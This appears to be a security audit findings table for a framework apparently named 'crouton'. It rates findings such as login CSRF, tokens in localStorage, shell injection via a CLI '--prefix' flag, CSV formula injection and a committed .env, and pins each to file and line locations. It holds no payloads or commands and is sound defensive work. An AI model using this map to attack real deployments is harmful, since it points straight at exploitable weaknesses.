| 🔴 Critical | Child create/update unvalidated                   | `register-create.ts:52-56`; `register-write-operation.ts:52-57`                               |
| 🔴 Critical | No validation/strip without `schema.ts`           | `crud-controller.factory.ts:87-95`                                                           |
| 🔴 High     | No `pageSize` cap                                 | `request.model.ts:8-24`; `zod.types.ts:3-4`                                                   |
| 🔴 High     | Dev endpoints gated only by env                   | `dev-mode.ts:18`; `dev-resources.controller.ts`; `register-schema-endpoints.ts:124-329`       |
| 🔴 High     | Schema-driven `javascript:` link + tabnabbing     | `resource.actions.ts:308-317,436-439`; `TableAction.schema.ts:37`                             |
| 🔴 High     | Login CSRF (no `state`, unbound `#token=`)        | `provider-oauth2.guard.ts:11-25`; `useCrouton.ts:410-416`                                     |
| 🔴 High     | Tokens in `localStorage`                          | `use-auth.ts:6,104,126-129`                                                                   |
| 🔴 High     | Keycloak no audience check                        | `presets.ts:24-31`; `verifier.ts:20-42`                                                       |
| 🔴 High     | Shell injection via `--prefix`                    | `create-crouton/src/runner.ts:563`                                                            |
| 🟡 Medium   | Verifier errors swallowed                         | `auth-middleware.guard.ts:57-66`                                                              |
| 🟡 Medium   | Filter/sort not allow-listed by default           | `read.repository.ts:45-61,149-154`                                                            |
| 🟡 Medium   | `roles.byEmail` ignores `email_verified`          | `claim-mapping.ts:46-51`                                                                      |
| 🟡 Medium   | CORS wide open in templates                       | `templates/regular/src/main.ts.tmpl:12`; `main.ts:20`                                         |
| 🟡 Medium   | No helmet / rate limiting                         | repo-wide                                                                                     |
| 🟡 Medium   | CSV formula injection                             | `csv.ts:67-81`                                                                                |
| 🟡 Medium   | Unvalidated project name / datasource flags       | `create-crouton/src/runner.ts:253-261`; `create-datasource/runner.ts:66-89`                    |
| 🟡 Medium   | `target="_blank"` no `rel`                        | `CollapseRow.vue:11-15,25-29`                                                                 |
| 🟡 Medium   | `v-html` in Markdown toolbar                      | `Markdown.vue:23`                                                                             |
| 🟡 Hygiene  | `.env` not ignored, committed                     | `.gitignore`; `examples/book-collection/.env`                                                 |
| 🟡 Hygiene  | Stale `package-lock.json`                         | repo root                                                                                     |
| 🟡 Hygiene  | 9 high / 11 mod / 2 low advisories; `minimumReleaseAge: 0` | `pnpm audit`; `pnpm-workspace.yaml`                                                   |
| 🟡 Hygiene  | Mutable action refs; inputs in `run:`             | `.github/workflows/*`                                                                         |
| 🟢 Low      | MCP arbitrary-path validate / regex injection     | `crouton-mcp/src/index.ts:151-152,196-198`                                                    |
